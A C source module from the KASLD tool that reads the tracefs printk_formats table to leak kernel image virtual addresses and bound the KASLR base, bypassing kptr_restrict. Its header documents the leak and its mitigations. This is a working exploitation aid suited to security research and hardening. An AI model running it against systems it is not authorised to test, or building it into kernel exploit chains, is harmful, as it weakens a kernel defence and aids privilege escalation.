// This file is part of KASLD - https://github.com/bcoles/kasld
//
// Harvest kernel image addresses from the ftrace printk-format table
// (/sys/kernel/tracing/printk_formats).
//
// The table lets a tracing tool turn a string's address back into the string.
// tracefs prints it as lines of
//   0x<addr> : "<format>"
// with a bare "0x%lx" — NOT through %pK and NOT behind the
// kallsyms_show_value() gate — so unlike /proc/kallsyms it is NOT subject to
// kptr_restrict. The file is mode 0444 and tracefs honours a "gid=" mount
// option, so on systems configured for unprivileged tracing (a "tracing" group)
// the table is readable without root.
//
// Three groups of entries are printed, always in this order:
//   1. the trace_printk() formats of the kernel image
//   2. the tracepoint strings, which only the kernel image can have
//   3. the trace_printk() formats of modules
// The first two are addresses in the image, present from boot. The third are
// not: the kernel copies a module's formats to its heap and prints the address
// of the copy. A heap address is far from the image on x86_64, and on most
// other architectures falls in the same window, below the image or above it.
//
// The name of the RCU flavour is a tracepoint string, printed since v3.12 by
// every kernel with the tree implementation of RCU, which every SMP kernel
// has. So each line down to the last such name is in the image. Such an
// address is an interior point of the image: it bounds the image base from
// above, and with the image size from below. Where no such name is printed,
// the entries are emitted as members of the window only, and shape the likely
// range alone.
//
// Leak primitive:
//   Data leaked:      kernel image virtual addresses (format strings)
//   Kernel subsystem: kernel/trace — the __trace_printk_fmt and
//                     __tracepoint_str sections
//   Data structure:   __trace_printk_fmt, __tracepoint_str,
//                     trace_bprintk_fmt_list
//   Address type:     virtual (kernel image, or heap for a module's format)
//   Method:           parsed (tracefs table read)
//   Status:           information exposure (raw 0x%lx, no kptr_restrict gate)
//   Access check:     tracefs mount perms only (file is 0444); NOT
//   kptr_restrict
//
// Caveat: the file exists only on a kernel built with CONFIG_TRACING, which is
// what builds kernel/trace/trace_printk.c.
//
// Mitigations:
//   Mount tracefs root-only (omit gid=) to deny unprivileged reads. There is no
//   kptr_restrict gate on the printed address, so kptr_restrict does not help.
//   Kernel lockdown closes it in confidentiality mode only. LOCKDOWN_TRACEFS
//   is ordered after LOCKDOWN_INTEGRITY_MAX in enum lockdown_reason, so
//   integrity mode permits the read, and Secure Boot selects integrity.
// ---
// <bcoles@gmail.com>

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

KASLD_EXPLAIN(
    "Reads kernel image addresses from the ftrace printk format table "
    "(/sys/kernel/tracing/printk_formats). Each entry is printed as a bare "
    "0x%lx address, with no kptr_restrict / kallsyms_show_value gate, so it "
    "discloses real kernel addresses where /proc/kallsyms would be masked. The "
    "file is mode 0444 under tracefs (gid=-mountable), so it can be readable "
    "without root on systems set up for unprivileged tracing. The entries "
    "built into the kernel come first, and each is an interior point bounding "
    "the image base. The entries of modules follow, and are heap addresses: "
    "the name of the RCU flavour, always a built-in entry, tells the two "
    "apart. Needs CONFIG_TRACING.");

KASLD_META("method:parsed\n"
           "phase:inference\n"
           "discloses:virtual\n"
           "source:files\n"
           "config:CONFIG_TRACING\n"
           "lockdown:confidentiality\n"
           "note:bypasses_kptr_restrict\n");

static const char *const PATHS[] = {
    "/sys/kernel/tracing/printk_formats",
    "/sys/kernel/debug/tracing/printk_formats",
};

/* The lowest and the highest address of a set. */
struct span {
  unsigned long lo, hi; /* lo = 0 while the set is empty */
};

static void span_add(struct span *s, unsigned long addr) {
  if (s->lo == 0 || addr < s->lo)
    s->lo = addr;
  if (addr > s->hi)
    s->hi = addr;
}

/* True if `text`, the part of a line after the address, holds the name of an
 * RCU flavour and nothing else. */
static int is_rcu_name(const char *text) {
  static const char *const names[] = {
      " : \"rcu_sched\"\n", " : \"rcu_preempt\"\n", " : \"rcu_bh\"\n"};
  for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); i++)
    if (strcmp(text, names[i]) == 0)
      return 1;
  return 0;
}

/* Emit the lowest and highest witnesses: the low point bounds the image base
 * from above tightly, the high point bounds it from below (with the image
 * size). Both are interior samples. */
static void state_span(enum kasld_region region, const struct span *s) {
  kasld_result_sample(KASLD_TYPE_VIRT, region, s->lo, "printk_fmt",
                      CONF_PARSED);
  if (s->hi != s->lo)
    kasld_result_sample(KASLD_TYPE_VIRT, region, s->hi, "printk_fmt",
                        CONF_PARSED);
}

int main(int argc, char **argv) {
  kasld_cli(argc, argv);

  kasld_info("searching the tracefs printk_formats for kernel pointers ...");
  FILE *f = NULL;
  const char *path = NULL;
  for (size_t i = 0; i < sizeof(PATHS) / sizeof(PATHS[0]); i++) {
    f = kasld_fopen(PATHS[i], "r");
    if (f) {
      path = PATHS[i];
      break;
    }
    if (errno == EACCES || errno == EPERM)
      return KASLD_EXIT_NOPERM;
  }
  if (!f)
    return KASLD_EXIT_UNAVAILABLE;

  kasld_info("reading %s ...", path);

  struct span all = {0, 0};   /* every entry read so far */
  struct span image = {0, 0}; /* those known to be the image's own */
  char *line = NULL;
  size_t size = 0;

  while (getline(&line, &size, f) != -1) {
    unsigned long a;
    const char *e;
    if (!kasld_addr_parse(line, 16, &a, &e) || strncmp(e, " : ", 3) != 0)
      continue;
    if (a != 0 && kasld_addr_is_kernel_text(a))
      span_add(&all, a);
    /* Only the image is in the text window on x86_64, so no name is needed
     * there. */
    if (TEXT_WINDOW_EXCLUSIVE || is_rcu_name(e))
      image = all;
  }
  free(line);
  fclose(f);

  if (image.lo) {
    kasld_found("kernel image format addresses: 0x%lx-0x%lx", image.lo,
                image.hi);
    state_span(REGION_KERNEL_TEXT, &image);
  } else if (all.lo) {
    kasld_found("format addresses, kernel image or heap: 0x%lx-0x%lx", all.lo,
                all.hi);
    state_span(REGION_KERNEL_TEXT_BAND, &all);
  } else {
    kasld_info("no kernel image addresses in printk_formats");
    return KASLD_EXIT_UNAVAILABLE;
  }
  return 0;
}
